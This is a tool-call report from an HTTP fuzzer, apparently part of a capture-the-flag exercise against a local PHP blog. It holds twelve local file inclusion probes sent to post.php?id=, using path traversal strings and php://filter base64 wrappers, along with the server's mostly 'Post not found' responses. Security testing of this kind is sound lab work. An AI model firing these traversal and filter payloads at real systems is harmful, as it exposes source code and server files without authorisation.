# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mrel8ShzyJQEHbnPyFXDZ3D1Y4
- **Identifier**: lfi_prefix_concat_probes

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 300
max-requests: 12
method: GET
query: {}
redirect-times: 3
regexp-match: Post not found|root:|FLAG
runtime_id: 7fa6b7b2-e90a-437f-8993-af753c718626
timeout: 10
url: http://127.0.0.1:32875/post.php?id={{params(payload)}}
variables:
    payload:
        - ../ScriptKiddie.php
        - ../posts/ScriptKiddie.php
        - posts/ScriptKiddie.php
        - ../../posts/ScriptKiddie.php
        - ../../../posts/ScriptKiddie.php
        - ./ScriptKiddie.php
        - /ScriptKiddie.php
        - ScriptKiddie.php/../ScriptKiddie.php
        - .././ScriptKiddie.php
        - php://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php
        - php://filter/read=convert.base64-encode/resource=ScriptKiddie.php
        - php://filter/convert.base64-encode/resource=ScriptKiddie.php
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 7971,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=../ScriptKiddie.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Post not found|root:|FLAG",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /post.php?id=../ScriptKiddie.php HTTP/1.1\r\nHost: 127.0.0.1:32875\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 201,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 08:21:05 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 7971\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | How a Script Kiddie Tried to Hack the Unhackable\u003c/title\u003e\n    \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003c!-- Navigation Bar --\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-light bg-light\"\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003c!-- Navbar content split into two halves with flexbox --\u003e\n        \u003cdiv class=\"d-flex justify-content-between w-100\"\u003e\n            \u003c!-- Left side with \"Encoder64 Blog\" --\u003e\n            \u003ca class=\"navbar-brand\" href=\"/index.php\"\u003eEncoder64 Blog\u003c/a\u003e\n\n            \u003c!-- Right side with navigation links and toggler button --\u003e\n            \u003cdiv\u003e\n                \u003cbutton class=\"navbar-toggler\" type=\"button\" data-bs-toggle=\"collapse\" data-bs-target=\"#navbarNavAltMarkup\" aria-controls=\"navbarNavAltMarkup\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                    \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n                \u003c/button\u003e\n                \u003cdiv class=\"collapse navbar-collapse justify-content-end\" id=\"navbarNavAltMarkup\"\u003e\n                    \u003cdiv class=\"navbar-nav\"\u003e\n                        \u003ca class=\"nav-link active\" aria-current=\"page\" href=\"/index.php\"\u003eHome\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/about.php\"\u003eAbout\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/contact.php\"\u003eContact\u003c/a\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    How a Script Kiddie Tried to Hack the Unhackable                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    A humorous recount of a failed attempt to exploit my blog with a simple LFI vulnerability.                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                \u003cdiv class=\"container mt-5\"\u003e\n    \u003cimg style=\"max-height: 600px;\" src=\"static/images/script_kiddie.jpg\"  class=\"img-fluid mb-4\"\u003e\n    \u003cp\u003e\n        In the vast, echoing chambers of the internet, there lurks a variety of creatures. Today, let's talk about one of the lesser, yet noisily annoying entities: the script kiddie. Oh, and not just any kiddie—a wannabe cyberpunk who thought they could tango with Encoder64 using a textbook LFI trick. Cute, right?\n    \u003c/p\u003e\n    \u003ch2\u003eThe Myth, The Legend\u003c/h2\u003e\n    \u003cp\u003e\n        As many of you know, my journey in the cyber realm is paved with the shattered dreams of those who dared to challenge my digital fortress. It's not just about the skills, but the sheer audacity to think outside the box—something our little intruder sorely lacks.\n    \u003c/p\u003e\n    \u003ch2\u003eScript Kiddie's Folly\u003c/h2\u003e\n    \u003cp\u003e\n        Let's set the scene: a quiet night, the hum of server fans filling the air, and then, a blip. A laughable attempt to exploit a well-documented LFI vulnerability. For those in the know, LFI lets you include files on a server through the web browser. It's like trying to sneak into a dragon's lair wearing a suit made of steaks. But alas, this dragon bites back.\n    \u003c/p\u003e\n    \u003cp\u003e\n        Our intrepid hacker, let's call them \"PwnZilla123,\" decided it was their moment to shine by dropping a URL parameter straight out of a \"Hacking 101\" YouTube tutorial. Unfortunately for PwnZilla123, not only does my site run on a fortress of custom-coded security, it also snickers at such pedestrian moves.\n    \u003c/p\u003e\n    \u003ch2\u003ePhilosophy of a Hacker\u003c/h2\u003e\n    \u003cp\u003e\n        While I craft digital shields and wield binary swords, I also preach and practice the ethical creed. My battlefield is strewn with the fallen scripts and broken codes of those who oppose the sanctity of the internet, yet I stand not as a destroyer, but as a protector.\n    \u003c/p\u003e\n    \u003ch2\u003eLessons Learned?\u003c/h2\u003e\n    \u003cp\u003e\n        What can we learn from PwnZilla123's misadventure? First, if you aim at kings, you best not miss. Second, real hacking isn't something you can learn from an online crash course or get with a tool you downloaded from some shady corner of the internet.\n    \u003c/p\u003e\n    \u003ch2\u003eLegacy and Future\u003c/h2\u003e\n    \u003cp\u003e\n        As I continue my watch over our digital domains, let this be a lesson to all script kiddies: Encoder64 is watching, always watching. And to the rest of my fellow netizens, sleep soundly. For every PwnZilla123, there's an Encoder64, guarding the gates, one hack at a time.\n    \u003c/p\u003e\n\u003c/div\u003e            \u003c/div\u003e\n\n            \u003c!-- ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3988127016.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 08:21:05 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 7971\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | How a ",
      "response_received": true,
      "response_size": 8170,
      "response_truncated": true,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32875/post.php?id=../ScriptKiddie.php"
    },
    {
      "artifact_error": null,
      "body_size": 5326,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=../posts/ScriptKiddie.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Post not found|root:|FLAG",
      "regexp_match_count": 3,
      "regexp_matches": [
        "   6 | Content-Type: text/html; charset=UTF-8\r\n   7 | Content-Length: 5326\r\n   8 | \r\n   9 \u003e \u003cp\u003ePost not found.\u003c/p\u003e\n           ^~~~~~~~~~~~~~~   \n  10 | \u003c!DOCTYPE html\u003e\n  11 | \u003chtml lang=\"en\"\u003e\n  12 | \u003chead\u003e\n",
        "  11 | \u003chtml lang=\"en\"\u003e\n  12 | \u003chead\u003e\n  13 |     \u003cmeta charset=\"UTF8\"\u003e\n  14 \u003e     \u003ctitle\u003eEncoder64 Blog | Post not found\u003c/title\u003e\n                                    ^~~~~~~~~~~~~~~      \n  15 |     \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n  16 | \u003c/head\u003e\n  17 | \u003cbody\u003e\n",
        "  45 |         \u003cdiv class=\"container\"\u003e\n  46 |             \u003cdiv class=\"text-center my-5\"\u003e\n  47 |                 \u003ch1 class=\"fw-bolder\"\u003e\n  48 \u003e                     Post not found                \u003c/h1\u003e\n                            ^~~~~~~~~~~~~~~                   \n  49 |                 \u003cp class=\"lead mb-3\"\u003e\n  50 |                     --                \u003c/p\u003e\n  51 |             \u003c/div\u003e\n"
      ],
      "regexp_valid": true,
      "request": "GET /post.php?id=../posts/ScriptKiddie.php HTTP/1.1\r\nHost: 127.0.0.1:32875\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 207,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 08:21:05 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 5326\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | Post not found\u003c/title\u003e\n    \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003c!-- Navigation Bar --\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-light bg-light\"\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003c!-- Navbar content split into two halves with flexbox --\u003e\n        \u003cdiv class=\"d-flex justify-content-between w-100\"\u003e\n            \u003c!-- Left side with \"Encoder64 Blog\" --\u003e\n            \u003ca class=\"navbar-brand\" href=\"/index.php\"\u003eEncoder64 Blog\u003c/a\u003e\n\n            \u003c!-- Right side with navigation links and toggler button --\u003e\n            \u003cdiv\u003e\n                \u003cbutton class=\"navbar-toggler\" type=\"button\" data-bs-toggle=\"collapse\" data-bs-target=\"#navbarNavAltMarkup\" aria-controls=\"navbarNavAltMarkup\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                    \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n                \u003c/button\u003e\n                \u003cdiv class=\"collapse navbar-collapse justify-content-end\" id=\"navbarNavAltMarkup\"\u003e\n                    \u003cdiv class=\"navbar-nav\"\u003e\n                        \u003ca class=\"nav-link active\" aria-current=\"page\" href=\"/index.php\"\u003eHome\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/about.php\"\u003eAbout\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/contact.php\"\u003eContact\u003c/a\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    Post not found                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    --                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                            \u003c/div\u003e\n\n            \u003c!-- Sidebar Widgets Column --\u003e\n            \u003cdiv class=\"col-md-4\"\u003e\n    \u003c!-- Search Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eSearch\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"input-group\"\u003e\n                \u003cinput type=\"text\" class=\"form-control\" placeholder=\"Search for...\"\u003e\n                \u003cspan class=\"input-group-append\"\u003e\n                    \u003cbutton class=\"btn btn-secondary\" type=\"button\"\u003eGo!\u003c/button\u003e\n                \u003c/span\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Categories Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eCategories\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"row\"\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eWeb Design\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eHTML\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eFreebies\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eJavaScript\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eCSS\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eTutorials\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Side Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eLive Visitors\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003ch6\u003eCurrent Live Visitors: \u003cspan id=\"visitorCount\"\u003e0\u003c/span\u003e\u003c/h6\u003e\n            \u003cp\u003eTop Countries:\u003c/p\u003e\n            \u003cul id=\"visitorCountries\"\u003e\n            \u003c/ul\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/div\u003e\n\n\u003cscript type=\"text/javascript\"\u003e\n    document.addEventListener('DOMContentLoaded', function() {\n        const countries = [\"Argentina\", \"Poland\", \"USA\", \"Canada\", \"Brazil\", \"India\", \"Germany\", \"France\", \"Australia\", \"Japan\", \"South Korea\", \"South Africa\"];\n        \n        function updateVisitors() {\n            const visitorCount = Math.floor(Math.random() * 500) + 100;\n            document.getElementById('visitorCount').innerText = visitorCount;\n            const selectedCountries = [];\n            for (let i = 0; i \u003c 3; i++) {\n                const index = Math.floor(Math.random() * countries.length);\n                if (!selectedCountries.includes(countries[index])) {\n                    selectedCountries.push(countries[index]);\n                }\n            }\n            const ul = document.getElementById('visitorCountries');\n            ul.innerHTML = \"\";\n            selectedCountries.forEach(country =\u003e {\n                const li = ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3627693061.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 08:21:05 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 5326\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eE",
      "response_received": true,
      "response_size": 5525,
      "response_truncated": true,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32875/post.php?id=../posts/ScriptKiddie.php"
    },
    {
      "artifact_error": null,
      "body_size": 5326,
      "duration_ms": 5,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=posts/ScriptKiddie.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Post not found|root:|FLAG",
      "regexp_match_count": 3,
      "regexp_matches": [
        "   6 | Content-Type: text/html; charset=UTF-8\r\n   7 | Content-Length: 5326\r\n   8 | \r\n   9 \u003e \u003cp\u003ePost not found.\u003c/p\u003e\n           ^~~~~~~~~~~~~~~   \n  10 | \u003c!DOCTYPE html\u003e\n  11 | \u003chtml lang=\"en\"\u003e\n  12 | \u003chead\u003e\n",
        "  11 | \u003chtml lang=\"en\"\u003e\n  12 | \u003chead\u003e\n  13 |     \u003cmeta charset=\"UTF8\"\u003e\n  14 \u003e     \u003ctitle\u003eEncoder64 Blog | Post not found\u003c/title\u003e\n                                    ^~~~~~~~~~~~~~~      \n  15 |     \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n  16 | \u003c/head\u003e\n  17 | \u003cbody\u003e\n",
        "  45 |         \u003cdiv class=\"container\"\u003e\n  46 |             \u003cdiv class=\"text-center my-5\"\u003e\n  47 |                 \u003ch1 class=\"fw-bolder\"\u003e\n  48 \u003e                     Post not found                \u003c/h1\u003e\n                            ^~~~~~~~~~~~~~~                   \n  49 |                 \u003cp class=\"lead mb-3\"\u003e\n  50 |                     --                \u003c/p\u003e\n  51 |             \u003c/div\u003e\n"
      ],
      "regexp_valid": true,
      "request": "GET /post.php?id=posts/ScriptKiddie.php HTTP/1.1\r\nHost: 127.0.0.1:32875\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 204,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 08:21:05 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 5326\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | Post not found\u003c/title\u003e\n    \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003c!-- Navigation Bar --\u003

... [truncated 34363 tokens, 132166 bytes and 1096 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

 body=5326 bytes, duration=7ms, keyword=0, regexp=3 (valid=true), filtered=false, error=<nil>
[info] [11/12] http://127.0.0.1:32875/post.php?id=php://filter/read=convert.base64-encode/resource=ScriptKiddie.php -> status=200, body=5326 bytes, duration=7ms, keyword=0, regexp=3 (valid=true), filtered=false, error=<nil>
[info] [12/12] http://127.0.0.1:32875/post.php?id=php://filter/convert.base64-encode/resource=ScriptKiddie.php -> status=200, body=5326 bytes, duration=6ms, keyword=0, regexp=3 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2827201733.txt
[info] === Batch Request Summary ===
Total: 12, Sent: 12, Responses: 12, Filtered: 0, Transport errors: 0
Status distribution: map[200:12]

--- Request #1 ---
URL: http://127.0.0.1:32875/post.php?id=../ScriptKiddie.php
Path: /post.php?id=../ScriptKiddie.php
HTTPS: false
Status: 200
Size: 7971 bytes
Duration: 6ms
request #1 packet (preview):
GET /post.php?id=../ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3988127016.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7971


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | How a 
Regexp Match: not found

--- Request #2 ---
URL: http://127.0.0.1:32875/post.php?id=../posts/ScriptKiddie.php
Path: /post.php?id=../posts/ScriptKiddie.php
HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 8ms
request #2 packet (preview):
GET /post.php?id=../posts/ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3627693061.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>E
Regexp Match [Post not found|root:|FLAG]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 5326
   8 | 
   9 > <p>Post not found.</p>
           ^~~~~~~~~~~~~~~   
  10 | <!DOCTYPE html>
  11 | <html lang="en">
  12 | <head>

Regexp Match [Post not found|root:|FLAG]:
  11 | <html lang="en">
  12 | <head>
  13 |     <meta charset="UTF8">
  14 >     <title>Encoder64 Blog | Post not found</title>
                                    ^~~~~~~~~~~~~~~      
  15 |     <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
  16 | </head>
  17 | <body>

Regexp Match [Post not found|root:|FLAG]:
  45 |         <div class="container">
  46 |             <div class="text-center my-5">
  47 |                 <h1 class="fw-bolder">
  48 >                     Post not found                </h1>
                            ^~~~~~~~~~~~~~~                   
  49 |                 <p class="lead mb-3">
  50 |                     --                </p>
  51 |             </div>


--- Request #3 ---
URL: http://127.0.0.1:32875/post.php?id=posts/ScriptKiddie.php
Path: /post.php?id=posts/ScriptKiddie.php
HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 5ms
request #3 packet (preview):
GET /post.php?id=posts/ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2677210739.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>E
Regexp Match [Post not found|root:|FLAG]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 5326
   8 | 
   9 > <p>Post not found.</p>
           ^~~~~~~~~~~~~~~   
  10 | <!DOCTYPE html>
  11 | <html lang="en">
  12 | <head>

Regexp Match [Post not found|root:|FLAG]:
  11 | <html lang="en">
  12 | <head>
  13 |     <meta charset="UTF8">
  14 >     <title>Encoder64 Blog | Post not found</title>
                                    ^~~~~~~~~~~~~~~      
  15 |     <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
  16 | </head>
  17 | <body>

Regexp Match [Post not found|root:|FLAG]:
  45 |         <div class="container">
  46 |             <div class="text-center my-5">
  47 |                 <h1 class="fw-bolder">
  48 >                     Post not found                </h1>
                            ^~~~~~~~~~~~~~~                   
  49 |                 <p class="lead mb-3">
  50 |                     --                </p>
  51 |             </div>


--- Request #4 ---
URL: http://127.0.0.1:32875/post.php?id=../../posts/ScriptKiddie.php
Path: /post.php?id=../../posts/ScriptKiddie.php
HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 5ms
request #4 packet (preview):
GET /post.php?id=../../posts/ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-245708314.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>E
Regexp Match [Post not found|root:|FLAG]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 5326
   8 | 
   9 > <p>Post not found.</p>
           ^~~~~~~~~~~~~~~   
  10 | <!DOCTYPE html>
  11 | <html lang="en">
  12 | <head>

Regexp Match [Post not found|root:|FLAG]:
  11 | <html lang="en">
  12 | <head>
  13 |     <meta charset="UTF8">
  14 >     <title>Encoder64 Blog | Post not found</title>
                                    ^~~~~~~~~~~~~~~      
  15 |     <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
  16 | </head>
  17 | <body>

Regexp Match [Post not found|root:|FLAG]:
  45 |         <div class="container">
  46 |             <div class="text-center my-5">
  47 |                 <h1 class="fw-bolder">
  48 >                     Post not found                </h1>
                            ^~~~~~~~~~~~~~~                   
  49 |                 <p class="lead mb-3">
  50 |                     --                </p>
  51 |             </div>


--- Request #5 ---
URL: http://127.0.0.1:32875/post.php?id=../../../posts/ScriptKiddie.php
Path: /post.php?id=../../../posts/ScriptKiddie.php
HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 7ms
request #5 packet (preview):
GET /post.php?id=../../../posts/ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-952891220.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>E
Regexp Match [Post not found|root:|FLAG]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 5326
   8 | 
   9 > <p>Post not found.</p>
           ^~~~~~~~~~~~~~~   
  10 | <!DOCTYPE html>
  11 | <html lang="en">
  12 | <head>

Regexp Match [Post not found|root:|FLAG]:
  11 | <html lang="en">
  12 | <head>
  13 |     <meta charset="UTF8">
  14 >     <title>Encoder64 Blog | Post not found</title>
                                    ^~~~~~~~~~~~~~~      
  15 |     <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
  16 | </head>
  17 | <body>

Regexp Match [Post not found|root:|FLAG]:
  45 |         <div class="container">
  46 |             <div class="text-center my-5">
  47 |                 <h1 class="fw-bolder">
  48 >                     Post not found                </h1>
                            ^~~~~~~~~~~~~~~                   
